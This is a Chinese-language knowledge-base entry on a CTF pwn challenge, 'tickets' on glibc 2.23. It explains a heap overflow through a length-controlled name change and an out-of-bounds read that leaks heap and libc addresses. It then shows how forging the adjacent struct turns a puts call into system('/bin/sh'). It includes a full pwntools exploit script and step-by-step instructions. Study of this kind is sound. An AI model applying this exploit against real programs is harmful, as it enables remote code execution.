---
id: ctf-pwn-heap-ticket-name-overflow-overread-puts-leak-owner-ptr-system
title: tickets 菜单堆题（glibc 2.23）：change 按可控 length 写 owner name 造成堆溢出；open 越界读泄堆与 puts/libc 地址，再溢出伪造相邻 ticket 结构把 puts 调用换 system 并用 /bin/sh 参数 getshell
type: scenario
domain: ctf
path: ctf/pwn
technique: ticket-name-length-heap-overflow-overread-leak-puts-got-system
tags:
- ctf
- pwn
- heap
- glibc-2.23
- heap-overflow
- libc-leak
- function-pointer-hijack
- system
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-16'
verification:
  verified_by: V1315
  verified_at: '2026-12-16T00:11:42+08:00'
  notes: 已对照原文该题 PoC 与文字核对：change(idx,length,name) 按可控 length 写 owner name 造成堆溢出，open 输出 name 越界读得 heap_addr 与 puts/libc 地址，再溢出写入 a*0x10+p64(0)+p64(0x21)+heap_addr+system 伪造相邻 ticket 把 puts 调用换 system，change(1,9,"/bin/sh") 后 open(1) 执行 system；已删除别名中含比赛名的子题名条目；dedup 仅自匹配（1 个 related 为 unsafe unlink 卡非同链）；三个 wikilink 存在；无 sources 字段，domain=ctf 与 path 第一段一致；无 CVE/版本。
url: /docs/ctf/pwn/ctf-pwn-heap-ticket-name-overflow-overread-puts-leak-owner-ptr-system/
draft: false
kb_aliases:
- tickets 堆溢出
- change owner name 堆溢出
- 越界读泄 puts
- 堆溢出覆盖 puts 为 system
---

## 一句话结论

菜单票据程序 `get(length, name)` 创建 ticket，`change(idx, length, name)` 修改 owner name 时以用户传入的 length 分配/写入而没有与已分配长度比较 → 堆溢出；`open(idx)` 按结构打印 owner name，先用超长 name 越界读到相邻堆块的堆指针与 libc 指针（puts 地址），算出 libc 基址；再用更大溢出写 `"a"*0x10 + p64(0) + p64(0x21) + p64(heap_addr) + p64(system)` 伪造相邻 ticket 结构，把 open 中的 puts 调用目标换成 system，配合 `change(1, 9, "/bin/sh\x00")` 让 `open(1)` 调 `system("/bin/sh")` 拿 shell。

## 原理

- 程序提供 `get`（创建票据并设 owner 名）、`open`（输出 "I'm a magic tickets.I will tell you who is my owner!" 并打印 owner name）、`change`（改 owner name），ticket 结构位于堆上且多个 ticket 相邻。
- `change` 用用户给出的长度作为写入长度（原文没贴完整源码，PoC 中 length 从 0x10 扩大到 0x21、0x29、0x29+8），超出原分配大小就会写到相邻 chunk/对象。
- 第一次溢出（`change(0, 0x21, "a"*0x20)` 后 `open(0)`）：打印的 name 没有在 0x20 处截断，继续读到相邻堆数据，recv 得到 heap_addr。
- 第二次溢出（`change(0, 0x29, "a"*0x28)` 后 `open(0)`）：继续读得 puts 的 libc 地址（相邻结构/指针中的函数地址），`libc.address = puts_addr - libc.symbols["puts"]`。
- 第三次溢出（`change(0, 0x29+8, "a"*0x10 + p64(0) + p64(0x21) + p64(heap_addr) + p64(system))`）：写穿到 ticket[1] 的结构，伪造 chunk 头（0x21）并把结构中会被 open 调用的函数指针（原文表述为『覆盖 puts 为 system』）改成 system、参数字段指向堆上地址。
- `change(1, 9, "/bin/sh\x00")` 把 /bin/sh 写入 ticket[1] 的 name，`open(1)` 触发 system("/bin/sh")。

## 触发条件

- 菜单堆程序提供可控长度写 name 的 change 且无长度上限，同时 open 会输出/调用 name；
- 多个 ticket 结构在堆上相邻、布局可预测（glibc 2.23、无 tcache 干扰）；
- 存在可被溢出穿越覆盖的函数指针/调用目标（如 puts→system）与可控参数指针；
- 有可泄 libc 的指针来源（GOT/堆内指针）。

## 利用步骤

1. `get(0x10,"A1Lin1"); get(0x10,"A1Lin2")` 分配两个相邻 ticket。
2. `change(0, 0x21, "a"*0x20); open(0)`，从回显读到越界的 heap_addr。
3. `change(0, 0x29, "a"*0x28); open(0)`，读到 puts 地址，`libc.address = puts_addr - puts 偏移`。
4. `change(0, 0x29+8, "a"*0x10 + p64(0) + p64(0x21) + p64(heap_addr) + p64(libc.symbols["system"]))` 伪造相邻 ticket 结构。
5. `change(1, 9, "/bin/sh\x00")`，`open(1)` 调 system("/bin/sh")。
6. 交互 `cat flag` 拿结果。

## PoC

```python
libc = ELF("./libc-2.23.so")
get(0x10, "A1Lin1"); get(0x10, "A1Lin2")
change(0, 0x21, "a"*0x20); open(0)
heap_addr = u64(p.recv(6).ljust(8, "\x00"))
change(0, 0x29, "a"*0x28); open(0)
puts_addr = u64(p.recv(6).ljust(8, "\x00"))
libc.address = puts_addr - libc.symbols["puts"]
change(0, 0x29+8, "a"*0x10 + p64(0) + p64(0x21) + p64(heap_addr) + p64(libc.symbols["system"]))
change(1, 9, "/bin/sh\x00")
open(1)
```

## 变体与关联

- 关联：[[binary-pwn-heap-bamboobox-change-overflow-unlink-global-ptr-got-onegadget]]（change 长度溢出的同类堆题）、[[ctf-pwn-double-free-funcptr-table-freehook]]、[[binary-pwn-heap-glibc223-unsafe-unlink-chunks-array-got-system]]。
- 变体：溢出目标换 GOT/__free_hook；无 libc 泄露时可先 IO/puts 泄露；glibc 2.23 后可换 tcache poison。
- 边界：change 做长度校验/使用 strdup 原长度、ticket 结构不相邻或 glibc 新版本安全机制（安全链接/无 hook）时不成立。

## 检测与防御

- 检测（CTF 外）：change 请求 length 远大于原分配、name 输出越界长串；堆 chunk 头被写坏。
- 防御：修改字符串按原分配长度重新分配并校验长度上限；使用边界安全容器；堆保护（safe-linking、移除 hook、FORTIFY）。
